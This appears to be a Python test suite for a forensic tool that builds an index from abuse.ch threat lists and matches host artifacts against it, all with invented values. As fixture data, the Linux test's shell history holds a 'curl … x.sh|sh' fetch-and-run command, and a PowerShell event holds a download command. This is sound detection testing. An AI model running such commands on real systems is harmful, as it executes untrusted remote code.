"""The abuse.ch index and the table made from it.

No test uses the network, and every value is invented.
"""

from __future__ import annotations

import csv
import io
import logging
import sqlite3
import types
import zipfile
from contextlib import closing
from datetime import datetime, timedelta, timezone

import pytest

from artifact_engine import cli, config
from artifact_engine.core import threat_intel as ti
from artifact_engine.core.runner import HandlerSkip
from artifact_engine.handlers import lin_threat_intel, win_threat_intel

KEY = "k" * 40
SHA1, MD5, SHA256 = "a1" * 20, "b2" * 16, "c3" * 32
IP, C2 = "8.8.4.4", "9.9.9.9"              # any public address


def _list(head: str, rows: list[str], updated: str = "2027-01-01 10:00:00") -> bytes:
    return "\n".join(["#####", f"# Last updated: {updated} UTC   #", "#", f"# {head}", *rows,
                      f"# Number of entries: {len(rows)}"]).encode()


def _zip(data: bytes) -> bytes:
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as z:
        z.writestr("full.csv", data)
    return out.getvalue()


BAZAAR_HEAD = ('"first_seen_utc","sha256_hash","md5_hash","sha1_hash","reporter","file_name",'
               '"file_type_guess","mime_type","signature","clamav","vtpercent","imphash","ssdeep","tlsh"')
FOX_HEAD = ('"first_seen_utc","ioc_id","ioc_value","ioc_type","threat_type","fk_malware",'
            '"malware_alias","malware_printable","last_seen_utc","confidence_level",'
            '"is_compromised","reference","tags","anonymous","reporter"')
HAUS_HEAD = "id,dateadded,url,url_status,last_online,threat,tags,urlhaus_link,reporter"


def _bazaar(sha256=SHA256, sha1=SHA1, md5=MD5, name="ExampleRAT", vt_percent="45.21") -> str:
    return (f'"2026-12-01 08:00:00", "{sha256}", "{md5}", "{sha1}", "x", "a, b.exe", "exe", '
            f'"m", "{name}", "n/a", "{vt_percent}", "n/a", "n/a", "n/a"')


def _fox(entry, value, kind, conf="75", name="ExampleC2", first="2026-11-01 00:00:00") -> str:
    return (f'"{first}", "{entry}", "{value}", "{kind}", "botnet_cc", "win.x", "None", "{name}", '
            f'"", "{conf}", "False", "None", "t1,t2", "0", "x"')


def _haus(entry, url, tags="ExampleBot") -> str:
    return f'"{entry}","2026-12-05 00:00:00","{url}","online","2026-12-06 00:00:00",' \
           f'"malware_download","{tags}","l","x"'


LISTS = {
    ti.BAZAAR: _zip(_list(BAZAAR_HEAD, [_bazaar()])),
    ti.THREATFOX: _zip(_list(FOX_HEAD, [
        _fox(1, f"{C2}:443", "ip:port"), _fox(2, "c2.example.org", "domain", "100"),
        _fox(3, "http://Bad.example.org/a", "url", "50"), _fox(4, MD5, "md5_hash", "90")])),
    ti.URLHAUS: _zip(_list(HAUS_HEAD, [
        _haus(1, f"http://{IP}:8081/x.sh"), _haus(2, "https://files.example.net/p?q=1")])),
}


def _serve(monkeypatch, lists=LISTS) -> list[str]:
    asked = []

    def download(url):
        asked.append(url)
        source = next(s for s, base in ti._EXPORTS.items() if url.startswith(base.split("{")[0]))
        if isinstance(lists[source], Exception):
            raise lists[source]
        return lists[source]
    monkeypatch.setattr(ti, "download", download)
    return asked


@pytest.fixture
def assets(tmp_path, monkeypatch):
    _serve(monkeypatch)
    a = tmp_path / "assets"
    assert not ti.update(a, KEY).failed
    return a


def _ask(assets, kind, value):
    with closing(ti.open_index(assets)) as index:
        return index.lookup(kind, value)


# -- the index --------------------------------------------------------------- #
@pytest.mark.parametrize("value", [SHA1, SHA256])
def test_a_sample_is_found_by_any_of_its_hashes(assets, value):
    hit, = _ask(assets, "hash", value)
    assert (hit.source, hit.malware, hit.vt_percent) == (ti.BAZAAR, "ExampleRAT", 45.21)
    assert hit.reference.endswith(f"/sample/{SHA256}/")


def test_each_list_speaks_for_itself_with_its_own_rating(assets):
    hits = {h.source: h for h in _ask(assets, "hash", MD5)}
    assert hits[ti.THREATFOX].confidence == 90 and hits[ti.THREATFOX].vt_percent is None
    assert hits[ti.BAZAAR].confidence is None


def test_addresses_domains_and_urls(assets):
    assert _ask(assets, "ip", C2)[0].ports == "443"
    assert _ask(assets, "domain", "c2.example.org")[0].confidence == 100
    assert _ask(assets, "url", ti.split_url("HTTP://bad.example.org/a#frag")[0])
    assert _ask(assets, "ip", IP)[0].source == ti.URLHAUS       # a URL on a bare address
    assert _ask(assets, "url", "https://files.example.net/p?q=1")
    assert not _ask(assets, "domain", "files.example.net")      # a name hosts other things


def test_the_index_holds_no_listed_value_as_text(assets):
    """What an antivirus reading the file would see."""
    raw = (assets / ti.FOLDER / ti.INDEX).read_bytes()
    for text in ("example.org", "example.net", "http", "x.sh", C2, IP, SHA256, SHA1, MD5):
        assert text.encode() not in raw
    assert sorted(p.name for p in (assets / ti.FOLDER).iterdir()) == [ti.INDEX]


def test_an_entry_its_list_withdrew_is_kept(assets, monkeypatch):
    _serve(monkeypatch, {**LISTS, ti.THREATFOX: _list(FOX_HEAD, [_fox(9, "new.example.org", "domain")])})
    ti.update(assets, KEY)
    assert _ask(assets, "domain", "new.example.org") and _ask(assets, "domain", "c2.example.org")


def test_a_failed_list_is_named_and_the_others_go_in(assets, monkeypatch):
    new = _list(HAUS_HEAD, [_haus(7, "http://new.example.net/z")])
    _serve(monkeypatch, {**LISTS, ti.THREATFOX: ti.FetchError("HTTP 500"), ti.URLHAUS: new})
    done = ti.update(assets, KEY)
    assert list(done.failed) == [ti.THREATFOX]
    assert _ask(assets, "url", "http://new.example.net/z") and _ask(assets, "domain", "c2.example.org")


def test_a_list_cut_in_the_middle_adds_nothing(tmp_path, monkeypatch):
    def rows(self, rows):
        self.conn.execute("INSERT INTO listing (source, entry, kind, key) VALUES ('ThreatFox',1,'ip',1)")
        raise EOFError("cut")
    _serve(monkeypatch)
    monkeypatch.setattr(ti._Writer, "threatfox", rows)
    done = ti.update(tmp_path, KEY)
    assert ti.THREATFOX in done.failed
    with closing(sqlite3.connect(tmp_path / ti.FOLDER / ti.INDEX)) as conn:
        assert not conn.execute("SELECT * FROM listing WHERE source='ThreatFox'").fetchall()


def test_a_list_that_lost_a_column_is_refused(tmp_path, monkeypatch):
    bad = _list(FOX_HEAD.replace("confidence_level", "score"), [_fox(1, f"{C2}:1", "ip:port")])
    _serve(monkeypatch, {**LISTS, ti.THREATFOX: bad})
    assert "confidence_level" in ti.update(tmp_path, KEY).failed[ti.THREATFOX]


@pytest.mark.parametrize("age,name", [(None, ti.FULL), (1, ""), (20, ti.RECENT), (72, ti.FULL)])
def test_a_list_is_read_whole_only_when_it_must(age, name):
    now = datetime.now(timezone.utc)
    have = "" if age is None else (now - timedelta(hours=age)).strftime("%Y-%m-%d %H:%M:%S")
    assert ti._wanted(ti.BAZAAR, have, have, now) == name
    assert ti._wanted(ti.THREATFOX, have, have, now) == name
    assert ti._wanted(ti.URLHAUS, have, have, now) == (name and ti.FULL)


def test_a_list_is_read_whole_again_after_a_month():
    now = datetime.now(timezone.utc)
    day, month = ((now - timedelta(days=d)).strftime("%Y-%m-%d %H:%M:%S") for d in (1, 31))
    assert ti._wanted(ti.BAZAAR, day, month, now) == ti.FULL


def test_a_recent_list_without_the_percentage_keeps_the_one_known(assets, monkeypatch):
    _serve(monkeypatch, {**LISTS, ti.BAZAAR: _list(BAZAAR_HEAD, [_bazaar(name="n/a", vt_percent="n/a")])})
    ti.update(assets, KEY)
    hit, = _ask(assets, "hash", SHA1)
    assert (hit.malware, hit.vt_percent) == ("ExampleRAT", 45.21)


def test_a_second_update_the_same_morning_asks_for_nothing(tmp_path, monkeypatch):
    now = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S")
    lists = {ti.BAZAAR: _list(BAZAAR_HEAD, [_bazaar()], now), ti.URLHAUS: _list(HAUS_HEAD, [], now),
             ti.THREATFOX: _list(FOX_HEAD, [], now)}
    asked = _serve(monkeypatch, lists)
    ti.update(tmp_path, KEY)
    done = ti.update(tmp_path, KEY)
    assert len(asked) == 3 and not done.dates and not done.failed and done.hashes == 1


def test_two_runs_may_refresh_at_once(tmp_path, monkeypatch):
    import os
    import time
    _serve(monkeypatch)
    folder = tmp_path / ti.FOLDER
    folder.mkdir()
    left, other = folder / "index.db.1.new", folder / "index.db.2.new"
    left.write_bytes(b"")
    os.utime(left, (time.time() - 90000,) * 2)
    with open(other, "wb"), open(folder / f"index.db.{os.getpid()}.new", "wb"):
        ti.update(tmp_path, KEY)                # ours cannot be replaced: said, not raised
    assert other.is_file() and not left.exists()
    assert ti.update(tmp_path, KEY).dates and ti.open_index(tmp_path).close() is None


def test_the_suite_never_reads_the_developers_keys():
    from pathlib import Path
    checkout = Path(__file__).resolve().parents[1]
    assert checkout not in {c.parent for c in config.config_candidates()}


class _Response:
    def __init__(self, status, content=b"", headers=None, data=None, cut=False):
        self.status_code, self.content, self.cut = status, content, cut
        self.headers, self.data = headers or {}, data

    def __enter__(self):
        return self

    def __exit__(self, *a):
        return False

    def iter_content(self, size):
        import requests
        yield self.content
        if self.cut:
            raise requests.exceptions.ChunkedEncodingError("cut")

    def json(self):
        return self.data

    def raise_for_status(self):
        assert self.status_code < 400


def _ranged(body: bytes, etag=lambda start: "v1", most=10**9):
    """A server of `body` that cuts a connection after `most` bytes."""
    def get(url, headers, timeout, stream):
        a, b = map(int, headers["Range"][6:].split("-"))
        part = body[a:b + 1]
        return _Response(206, part[:most], {"Content-Range": f"bytes {a}-{b}/{len(body)}",
                                            "ETag": etag(a)}, cut=len(part) > most)
    return get


@pytest.mark.parametrize("most", [10**9, 300])
def test_a_large_file_comes_in_pieces_and_whole(monkeypatch, most):
    """Also when the server cuts every connection: each goes on from where it was."""
    import requests
    body = bytes(range(256)) * 50
    monkeypatch.setattr(ti, "_CHUNK", 1000)
    monkeypatch.setattr(requests, "get", _ranged(body, most=most))
    assert ti.download("http://x/") == body


def test_a_list_replaced_while_it_downloads_is_refused(monkeypatch):
    import requests
    monkeypatch.setattr(ti, "_CHUNK", 1000)
    monkeypatch.setattr(requests, "get", _ranged(bytes(9000), lambda a: "v1" if a < 5000 else "v2"))
    with pytest.raises(ti.FetchError, match="changed"):
        ti.download("http://x/")


def test_a_server_that_sends_nothing_ends(monkeypatch):
    import requests
    monkeypatch.setattr(requests, "get", _ranged(bytes(9000), most=0))
    monkeypatch.setattr(ti.time, "sleep", lambda s: None)
    with pytest.raises(ti.FetchError, match="ChunkedEncodingError"):
        ti.download("http://x/")


@pytest.mark.parametrize("status,text", [(403, "abusech_key"), (404, "404"), (429, "00:00 UTC")])
def test_a_refusal_is_said(monkeypatch, status, text):
    import requests
    monkeypatch.setattr(requests, "get", lambda *a, **k: _Response(status))
    with pytest.raises(ti.FetchError, match=text):
        ti.download("http://x/")


def test_no_error_repeats_the_key(tmp_path, monkeypatch, caplog):
    import requests

    def get(url, **kw):
        raise requests.ConnectionError(f"Max retries exceeded with url: {url}")
    monkeypatch.setattr(requests, "get", get)
    monkeypatch.setattr(ti.time, "sleep", lambda s: None)
    monkeypatch.setattr(ti.log, "propagate", True)
    done = ti.update(tmp_path, KEY)
    assert len(done.failed) == 3 and not ti.open_index(tmp_path)
    assert KEY not in str(done) and KEY not in caplog.text


@pytest.mark.parametrize("value,want", [
    ("0000" + SHA1, SHA1), (SHA1.upper(), SHA1), ("0" * 40, ""), ("xyz", ""),
    ("da39a3ee5e6b4b0d3255bfef95601890afd80709", ""), (None, "")])
def test_hashes_as_the_tables_write_them(value, want):
    assert ti.norm_hash(value) == want


def test_private_addresses_are_never_asked():
    assert not any(map(ti.norm_ip, ("10.0.0.5", "127.0.0.1", "172.16.0.5", "fe80::1%4", "*", "")))
    assert ti.norm_ip(f"::ffff:{C2}") == C2


# -- the tables -------------------------------------------------------------- #
def _table(machine, name, header, *rows):
    d = machine / "CSVs" / "X"
    d.mkdir(parents=True, exist_ok=True)
    with open(d / f"{name}.csv", "w", newline="", encoding="utf-8") as fh:
        csv.writer(fh).writerows([header, *rows])


def _ctx(machine, assets):
    out = machine / "CSVs" / "Detections" / ".work_threat_intel"
    out.mkdir(parents=True, exist_ok=True)
    return types.SimpleNamespace(evidence=machine / "C", out=out, tools=assets, assets=assets,
                                 machine_name="HOST-01", volume="C", log=logging.getLogger("t"))


def _read(ctx, name):
    p = ctx.out / f"{name}.csv"
    if not p.is_file():
        return []
    with open(p, encoding="utf-8", newline="") as fh:
        return list(csv.DictReader(fh))


def _payload(**data) -> str:
    import json
    return json.dumps({"EventData": {"Data": [{"@Name": k, "#text": v} for k, v in data.items()]}})


def test_windows_tables_against_the_index(tmp_path, assets):
    m = tmp_path / "HOST-01"
    _table(m, "art_amcache_unassociated_files", ["FullPath", "SHA1", "FileKeyLastWriteTimestamp"],
           [r"C:\Users\jdoe\a.exe", "0000" + SHA1, "2026-12-10 09:00:00.123"],
           [r"C:\ok.exe", "d4" * 20, "2026-12-10 09:00:00"])
    _table(m, "art_process_network", ["process", "path", "user", "sha1", "remote_ip", "remote_port",
                                      "socket_created_utc"],
           ["r.exe", r"C:\r.exe", "jdoe", "", C2, "8443", "2026-12-11 01:00:00"],
           ["r.exe", r"C:\r.exe", "jdoe", "", "10.0.0.5", "445", ""])
    _table(m, "art_evtx_sysmon", ["EventId", "TimeCreated", "Payload"],
           ["22", "2026-12-12 00:00:00", _payload(QueryName="c2.example.org", Image=r"C:\r.exe")],
           ["1", "2026-12-12 00:00:00", _payload(Image=r"C:\b.exe", Hashes=f"MD5={MD5.upper()}")])
    _table(m, "art_evtx_powershell_scripts", ["EventId", "TimeCreated", "Payload"],
           ["4104", "2026-12-13 00:00:00",
            _payload(ScriptBlockText="iwr 'https://files.example.net/p?q=1' -OutFile x")])
    _table(m, "art_evtx_security", ["EventId", "TimeCreated", "Payload"],
           ["4624", "2026-12-14 00:00:00", _payload(IpAddress=IP, LogonType="10", TargetUserName="jdoe")])
    ctx = _ctx(m, assets)
    win_threat_intel.run(ctx)
    rows = _read(ctx, "alert_threat_intel")
    got = {(r["indicator"], r["source"]): r for r in rows}
    assert set(got) == {(SHA1, ti.BAZAAR), (MD5, ti.BAZAAR), (MD5, ti.THREATFOX), (C2, ti.THREATFOX),
                        ("c2.example.org", ti.THREATFOX), ("https://files.example.net/p?q=1", ti.URLHAUS),
                        (IP, ti.URLHAUS)}
    sha = got[SHA1, ti.BAZAAR]
    assert (sha["path"], sha["first_seen_utc"]) == (r"C:\Users\jdoe\a.exe", "2026-12-10 09:00:00")
    c2 = got[C2, ti.THREATFOX]
    assert (c2["destination_port"], c2["listed_ports"], c2["confidence"]) == ("8443", "443", "75")
    assert got[IP, ti.URLHAUS]["user"] == "jdoe"
    assert [r["type"] for r in rows][:3] == ["hash"] * 3
    assert "level" not in rows[0]                      # the lists rate, the engine does not


def test_linux_reads_what_the_host_did_not_who_visited_it(tmp_path, assets):
    m = tmp_path / "HOST-02"
    _table(m, "art_executable_hashes", ["path", "md5", "sha1"], ["/tmp/x", MD5, SHA1])
    _table(m, "art_shell_history", ["user", "timestamp_utc", "command_line"],
           ["root", "", f"curl http://{IP}:8081/x.sh|sh"])
    _table(m, "art_log_auth", ["event", "source_ip", "user"], ["ssh_failed", C2, "root"])
    _table(m, "art_web_access", ["source_ip", "path"], [C2, "/"])
    ctx = _ctx(m, assets)
    lin_threat_intel.run(ctx)
    rows = _read(ctx, "alert_threat_intel")
    # one file, two hashes: one row per list
    assert sorted((r["type"], r["source"]) for r in rows) == [
        ("hash", ti.BAZAAR), ("hash", ti.THREATFOX), ("ip", ti.URLHAUS), ("url", ti.URLHAUS)]


def test_with_no_list_the_parser_is_skipped(tmp_path):
    with pytest.raises(HandlerSkip, match="abusech_key"):
        win_threat_intel.run(_ctx(tmp_path / "HOST-01", tmp_path / "none"))


def test_a_new_list_re_runs_only_this_parser(tmp_path):
    from artifact_engine.core import asset_state
    from artifact_engine.registry import load_parsers
    parsers = load_parsers(config.Config().parser_dirs)
    assert not any(asset_state.used(p, tmp_path) for p in parsers)
    (tmp_path / ti.FOLDER).mkdir()
    assert {p.id for p in parsers if asset_state.used(p, tmp_path)} == {
        "alert_threat_intel", "alert_threat_intel_linux"}


@pytest.mark.parametrize("age, want", [(timedelta(hours=23), False), (timedelta(hours=25), True)])
def test_a_run_refreshes_a_day_old_index(tmp_path, monkeypatch, age, want):
    cfg = config.Config(assets_dir=tmp_path, abusech_key=KEY)
    asked = []
    monkeypatch.setattr(ti, "update", lambda *a: asked.append(a))
    assert ti.due(tmp_path)                               # no index yet
    (tmp_path / ti.FOLDER).mkdir()
    with closing(sqlite3.connect(tmp_path / ti.FOLDER / ti.INDEX)) as c:
        c.execute("CREATE TABLE meta (name, value)")
        stamp = (datetime.now(timezone.utc) - age).strftime("%Y-%m-%d %H:%M:%S")
        c.executemany("INSERT INTO meta VALUES (?, ?)", [(s, stamp) for s in ti._EXPORTS])
        c.commit()
        cli._refresh_threat_lists(cfg)
        assert bool(asked) == want
        c.execute("DELETE FROM meta WHERE name = ?", (ti.THREATFOX,))
        c.commit()
    assert ti.due(tmp_path)                               # one list never came
    asked.clear()
    cli._refresh_threat_lists(config.Config(assets_dir=tmp_path))
    assert not asked                                      # no key, no network


def test_lists_that_cannot_be_kept_do_not_end_the_run(tmp_path, monkeypatch):
    _serve(monkeypatch)
    (tmp_path / ti.FOLDER).write_bytes(b"")            # a file where the folder goes
    cli._refresh_threat_lists(config.Config(assets_dir=tmp_path, abusech_key=KEY))


def test_the_lists_are_refreshed_before_the_parsers():
    import inspect
    src = inspect.getsource(cli._cmd_run)
    assert src.index("_refresh_threat_lists(cfg)") < src.index("scheduler.run_all(")


# -- the configuration -------------------------------------------------------- #
def test_the_key_is_read_and_never_shown(tmp_path):
    f = tmp_path / "c.yaml"
    f.write_text(f"abusech_key: '{KEY}'\n", encoding="utf-8")
    cfg = config.load_config(f)
    assert cfg.abusech_key == KEY and not cfg.notes
    assert KEY not in repr(cfg)


@pytest.mark.parametrize("text", [f"abusech_key: '{KEY} !'", f"abusech_key: [{KEY}", f"a: b: {KEY}"])
def test_a_config_error_never_repeats_a_key(tmp_path, text):
    f = tmp_path / "c.yaml"
    f.write_text(text, encoding="utf-8")
    with pytest.raises(config.ConfigError) as e:
        config.load_config(f)
    assert KEY[:10] not in str(e.value)       # YAML's own message cuts the line short
